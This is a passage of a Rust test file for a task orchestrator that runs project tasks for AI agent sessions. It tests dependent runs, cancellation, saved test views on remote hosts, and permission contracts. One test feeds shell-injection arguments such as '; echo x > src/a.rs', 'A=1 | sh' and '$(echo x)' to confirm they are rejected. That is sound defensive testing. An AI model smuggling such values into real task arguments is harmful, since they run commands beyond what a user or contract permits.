    let e = start(&ask(&repo, "bundle", ""), &[]).unwrap_err();
    assert!(e.to_string().contains("no machine named \"ghost\""), "{e}");
}

#[cfg(unix)]
#[test]
fn a_needed_task_that_fails_brings_nothing_back_and_stops_the_one_that_needs_it() {
    let _l = crate::orchestra::queue_test_lock();
    let repo = needs_project("needs-fail", &format!("{BUILD}; exit 3"));
    crate::orchestra::set_environment(&repo, Some("box"));
    let r = start(&ask(&repo, "bundle", ""), &[]).unwrap();
    let done = wait_for(&r, "the end", |x| x.state.ended());
    assert_eq!((done.state, done.exit), (State::Failed, Some(3)), "{done:?}");
    assert!(!repo.join("target").exists() && !repo.join("bundled").exists());
}

#[cfg(unix)]
#[test]
fn cancelling_a_run_cancels_the_task_it_is_waiting_for() {
    let _l = crate::orchestra::queue_test_lock();
    let repo = needs_project("needs-cancel", "sleep 60");
    let r = start(&ask(&repo, "bundle", ""), &[]).unwrap();
    let needed = r.needed.as_deref().unwrap().clone();
    wait_for(&needed, "the needed run", |x| x.state == State::Running);
    assert!(cancel(&r.id));
    assert_eq!(wait_for(&r, "the end", |x| x.state.ended()).state, State::Cancelled);
    assert_eq!(read_record(&record_path(&needed)).unwrap().state, State::Cancelled);
    assert!(!repo.join("bundled").exists());
}

#[test]
fn a_run_nobody_asked_for_is_in_every_tasks_item() {
    let p = project("nobody", "[[task]]\nname = \"a\"\ncmd = \"true\"\n");
    let nobody = prepare(&Ask { session: None, card: None, ..ask(&p, "a", "") }, &[]).unwrap();
    let v = status::build(std::slice::from_ref(&nobody), &[], &[], (0, 1, 0), 0);
    assert_eq!(v.for_session(Some("key-z"), None).0.len(), 1);
}

/// MOE-1522: what a contract says never holds for the command of a task too, over what the person allows in the project.
#[test]
fn a_contract_refuses_the_command_of_a_task() {
    use moe_core::permrules::{PermRule, Verdict};
    let p = project("contract", "[[task]]\nname = \"put-away\"\ncmd = \"git stash ${args}\"\n");
    let mut h = crate::host::Host::new();
    let mut s = crate::session::Session::new(1, moe_acp::AgentKind::Claude, p.clone(), moe_core::Level::Off);
    s.perm_mode = "bypassPermissions".into();
    s.contract = Some(moe_core::contract::Contract { files: vec![".".into()], never: vec!["Bash(git stash*)".into()] });
    h.sessions.push(s);
    h.perm_rules = vec![PermRule { verdict: Verdict::Allow, tool: "Bash".into(), pattern: Some("git *".into()), project: Some(project_tasks(&p).root.display().to_string()) }];
    let e = h.run_task(1, &serde_json::json!({"name": "put-away", "args": "push"})).unwrap_err();
    assert!(e.contains("Bash(git stash*)") && e.contains("denies"), "{e}");
}

/// MOE-1537: what a task does is not held, so with a contract its arguments run nothing else, in bypass mode too.
#[test]
fn a_contract_takes_only_plain_words_for_a_task_in_every_mode() {
    let _l = crate::orchestra::queue_test_lock();
    let p = project("contract-words", "[[task]]\nname = \"say\"\nqueue = \"other\"\ncmd = \"env ${args} true\"\n");
    let mut h = crate::host::Host::new();
    let mut s = crate::session::Session::new(1, moe_acp::AgentKind::Claude, p.clone(), moe_core::Level::Off);
    s.perm_mode = "bypassPermissions".into();
    h.sessions.push(s);
    let mut go = |contract: Option<&[&str]>, args: &str| {
        h.sessions[0].contract = contract.map(|f| moe_core::contract::Contract { files: f.iter().map(ToString::to_string).collect(), never: vec![] });
        h.run_task(1, &serde_json::json!({"name": "say", "args": args}))
    };
    for bad in ["; echo x > src/a.rs", "A=1 | sh", "$(echo x)", "A=1 > src/a.rs", "A=1 && echo x"] {
        for files in [&["."][..], &["docs"], &[]] {
            let e = go(Some(files), bad).unwrap_err();
            assert!(e.contains("args must be plain words"), "{bad}: {e}");
        }
    }
    // As the tasks of a project are called: nothing, a filter with its operators in quotes, a variable.
    for fine in ["", "PROFILE=dev", "A='test(a) | test(b)' B=\"c d\""] {
        go(Some(&["docs"]), fine).unwrap();
    }
    go(None, "A=1 && true").unwrap();
}

/// MOE-1516: a script that waits for a run hears of its end, and its agent is told only when the script went away first.
#[cfg(unix)]
#[test]
fn a_run_a_script_waits_for_is_only_shown_unless_the_script_goes_away() {
    let _l = crate::orchestra::queue_test_lock();
    let repo = moe_tmp::TempPath::dir("moe-run-waited");
    std::fs::create_dir_all(repo.join(".moe")).unwrap();
    std::fs::write(repo.join(".moe/tasks.toml"), "[[task]]\nname = \"ok\"\nqueue = \"other\"\ncmd = \"true\"\n").unwrap();
    let mut h = crate::host::Host::new();
    let mut s = crate::session::Session::new(1, moe_acp::AgentKind::Claude, repo.to_path_buf(), moe_core::Level::Off);
    s.running = true;
    let key = s.key.clone();
    h.sessions.push(s);
    let shown = |h: &crate::host::Host| h.session(1).unwrap().t.items.iter().filter(|i| matches!(i, moe_core::Item::User { system: Some(s), .. } if s == "note")).count();
    let told = |h: &crate::host::Host| h.session(1).unwrap().queued.len();
    let mut go = |waited: bool| {
        let said = h.run_task(1, &serde_json::json!({"name": "ok", "waited": waited})).unwrap();
        let id = said.lines().find_map(|l| l.strip_prefix("run_task ")).unwrap().split(' ').next().unwrap().to_string();
        let r = tracked().into_iter().find(|r| r.id == id).unwrap();
        assert_eq!(r.session.as_deref(), Some(key.as_str()));
        let done = wait_for(&r, "the end", |x| x.state.ended());
        let message = Some("[moe] task ok finished".to_string());
        h.run_task_events(vec![Event::State { record: done, message }]);
        (id, shown(&h), told(&h))
    };
    let (_, shown_1, told_1) = go(false);
    assert_eq!((shown_1, told_1), (0, 1), "nobody waits: the agent is told");
    let (id, shown_2, told_2) = go(true);
    assert_eq!((shown_2, told_2), (1, 1), "a script waits: the conversation shows it and the agent has it from the script");
    h.run_task(1, &serde_json::json!({"action": "tell", "id": id})).unwrap();
    assert_eq!(h.session(1).unwrap().queued.len(), 2, "the script went away before it knew");
}

/// Card MOE-1318: the tests of a run are Views of its project, here and on another machine, and most of all when one of them failed.
#[cfg(unix)]
#[test]
fn the_views_of_the_tests_of_a_run_are_in_its_project_wherever_it_ran() {
    let _l = crate::orchestra::queue_test_lock();
    let (repo, home, ssh) = fake_host("views");
    std::fs::create_dir_all(repo.join(".moe")).unwrap();
    let view = r#"{"title":"buys","steps":[{"label":"pay","picture":"a.png","ok":false}]}"#;
    // The host has a daemon, which answers for `moe browser`; here it is this program. The made-up host has the PATH of this one, so
    // its own is called by its place.
    let daemon = home.join(".local/share/moe/bin/moe-daemon");
    std::fs::create_dir_all(daemon.parent().unwrap()).unwrap();
    std::fs::write(&daemon, "#!/bin/sh\necho \"daemon $*\"\n").unwrap();
    std::fs::set_permissions(&daemon, std::os::unix::fs::PermissionsExt::from_mode(0o755)).unwrap();
    let test = format!(r#"command -v moe; there="$HOME/.cache/moe/bin/moe"; [ -x "$there" ] && "$there" browser hi; mkdir -p "$MOE_VIEWS"; echo p > "$MOE_VIEWS/a.png"; echo '{view}' > "$MOE_VIEWS/views.jsonl"; echo "moe browser: 1 tests {}"; exit 1"#, crate::saved_views::KEPT);
    std::fs::write(repo.join(".moe/tasks.toml"), format!("[[task]]\nname = \"e2e\"\nqueue = \"other\"\ncmd = \"\"\"\n{}\"\"\"\n", test.replace('\\', "\\\\"))).unwrap();
    std::fs::create_dir_all(crate::settings::data_dir()).unwrap();
    std::fs::write(remote::hosts_path(), "box = \"user@example.com\"\n").unwrap();
    *remote::FAKE_SSH.lock().unwrap_or_else(std::sync::PoisonError::into_inner) = Some(ssh);

    let mut host = crate::host::Host::new();
    host.projects.push(repo.clone());
    let mut s = crate::session::Session::new(1, moe_acp::AgentKind::Claude, repo.clone(), moe_core::Level::Off);
    s.key = ask(&repo, "e2e", "").session.unwrap();
    host.sessions.push(s);
    let actor = crate::actor::HostActor::start(host);
    let h = actor.handle();
    for (n, on) in [(1, None), (2, Some("box"))] {
        crate::orchestra::set_environment(&repo, on);
        let r = start(&ask(&repo, "e2e", ""), &[]).unwrap();
        let done = wait_for(&r, "the end", |x| x.state.ended());
        let log = std::fs::read_to_string(&done.log).unwrap_or_default();
        assert_eq!((done.state, done.exit, done.remote()), (State::Failed, Some(1), on), "{log}");
        // Where these tests are themselves a run on a host, the `moe` of that host may come before the one of `bin-run`.
        let moe = if on.is_some() { "daemon browser hi" } else { "/moe" };
        assert!(log.lines().any(|l| l.ends_with(moe)), "`moe browser` is there: {log}");
        let there = home.join(remote::views(&done.id));
        assert!(!there.exists(), "nothing stays on the other machine");
        h.test_call("events", move |host| host.run_task_events(vec![Event::State { record: done, message: None }])).unwrap();
        let end = Instant::now() + Duration::from_secs(20);
        while h.test_read("kept", |host| host.session(1).unwrap().tests_kept).unwrap() < n {
            assert!(Instant::now() < end, "{on:?}: the Views were not kept");
            std::thread::sleep(Duration::from_millis(20));
        }
        let project = crate::orchestra::project_key(&repo);
        let all = crate::store::with("test", |db| db.views_of(&project, 9)).unwrap();
        let [one] = &all[..] else { panic!("the second run takes the place of the first: {all:?}") };
        let one = crate::saved_views::listed(one.clone());
        assert_eq!((one.title.as_str(), one.ran, one.failed, one.picture.is_some()), ("buys", true, 1, true), "{on:?}");
    }
}
